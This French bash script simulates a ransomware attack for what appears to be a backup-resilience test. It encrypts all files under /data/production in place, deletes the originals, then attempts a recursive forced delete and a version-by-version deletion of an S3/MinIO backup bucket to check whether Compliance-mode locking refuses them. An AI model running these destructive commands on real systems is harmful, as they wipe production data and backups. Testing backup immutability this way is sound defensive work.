#!/bin/bash
# Simule, côté machine victime, un rançongiciel de type crypto-ransomware
# (MITRE ATT&CK T1486, "Data Encrypted for Impact") : chiffrement rapide
# des fichiers de production en place, puis tentative de destruction des
# sauvegardes correspondantes avec les identifiants IAM déjà détenus par
# l'attaquant (hypothèse de départ du protocole, chapitre 3).
#
# La destruction se fait en deux temps, comme le ferait un attaquant qui
# dispose de droits s3:* :
#   1. suppression ordinaire des objets (sans identifiant de version) ;
#      sur un bucket versionné, elle ne pose que des marqueurs de
#      suppression et ne détruit aucune donnée ;
#   2. suppression de chaque version, une par une (--version-id) : chaque
#      version de données est attaquée individuellement, pour que le
#      refus du mode Compliance soit constaté sur toutes, et pas seulement
#      sur la première. Les suppressions sont lancées 16 à la fois pour que
#      la durée de l'attaque, comprise dans le RTO, reste raisonnable.
# Le résultat de chaque étape est enregistré pour l'indicateur de résistance.
set -euo pipefail

BUCKET="$1"
PREFIX="$2"
PRODUCTION_DIR="/data/production"
CLE_CHIFFREMENT="rancongiciel-simule-non-reel"
PARALLELISME=16

echo "[attaque] chiffrement en place de ${PRODUCTION_DIR}"
find "$PRODUCTION_DIR" -type f ! -name '*.locked' | while read -r fichier; do
    openssl enc -aes-256-cbc -pbkdf2 -salt -pass "pass:${CLE_CHIFFREMENT}" \
        -in "$fichier" -out "${fichier}.locked" 2>/dev/null
    rm -f "$fichier"
done
echo "[attaque] chiffrement local terminé"

rm -f /signal/attaque_resultat /signal/attaque_resultat.log
: > /tmp/suppression_versions.log

echo "[attaque] étape 1 : suppression des objets de ${BUCKET}/${PREFIX}"
if mc rm --recursive --force "local/${BUCKET}/${PREFIX}" > /tmp/suppression_objets.log 2>&1; then
    echo "suppression_objets=succes" >> /signal/attaque_resultat
else
    echo "suppression_objets=echec" >> /signal/attaque_resultat
fi

echo "[attaque] étape 2 : suppression version par version de ${BUCKET}/${PREFIX}"
# Une ligne par version restante : clé, identifiant de version, marqueur de suppression (true/false).
mc ls --recursive --versions --json "local/${BUCKET}/${PREFIX}" 2>/dev/null \
    | jq -r 'select(.status == "success" and (.versionId // "") != "")
             | [.key, .versionId, ((.isDeleteMarker // false) | tostring)] | @tsv' \
    > /tmp/versions.tsv || true

supprimer_version() {
    local cle="$1" version="$2" marqueur="$3"
    if mc rm --version-id "$version" "local/${BUCKET}/${PREFIX}/${cle}" >> /tmp/suppression_versions.log 2>&1; then
        printf '%s\tsupprimee\n' "$marqueur"
    else
        printf '%s\trefusee\n' "$marqueur"
    fi
}
export -f supprimer_version
export BUCKET PREFIX
xargs -P "$PARALLELISME" -L 1 bash -c 'supprimer_version "$@"' _ < /tmp/versions.tsv > /tmp/suppressions.tsv || true

# Seules les versions de données comptent pour la résistance ; les marqueurs de
# suppression posés à l'étape 1 ne contiennent aucune donnée.
compter() { awk -F'\t' -v m="false" -v r="$1" '$1 == m && ($2 == r || r == "")' /tmp/suppressions.tsv | wc -l | tr -d ' '; }
{
    echo "versions_donnees=$(compter "")"
    echo "versions_donnees_supprimees=$(compter supprimee)"
    echo "versions_donnees_refusees=$(compter refusee)"
} >> /signal/attaque_resultat

cat /tmp/suppression_objets.log /tmp/suppression_versions.log > /signal/attaque_resultat.log
echo "[attaque] tentatives de suppression terminées"
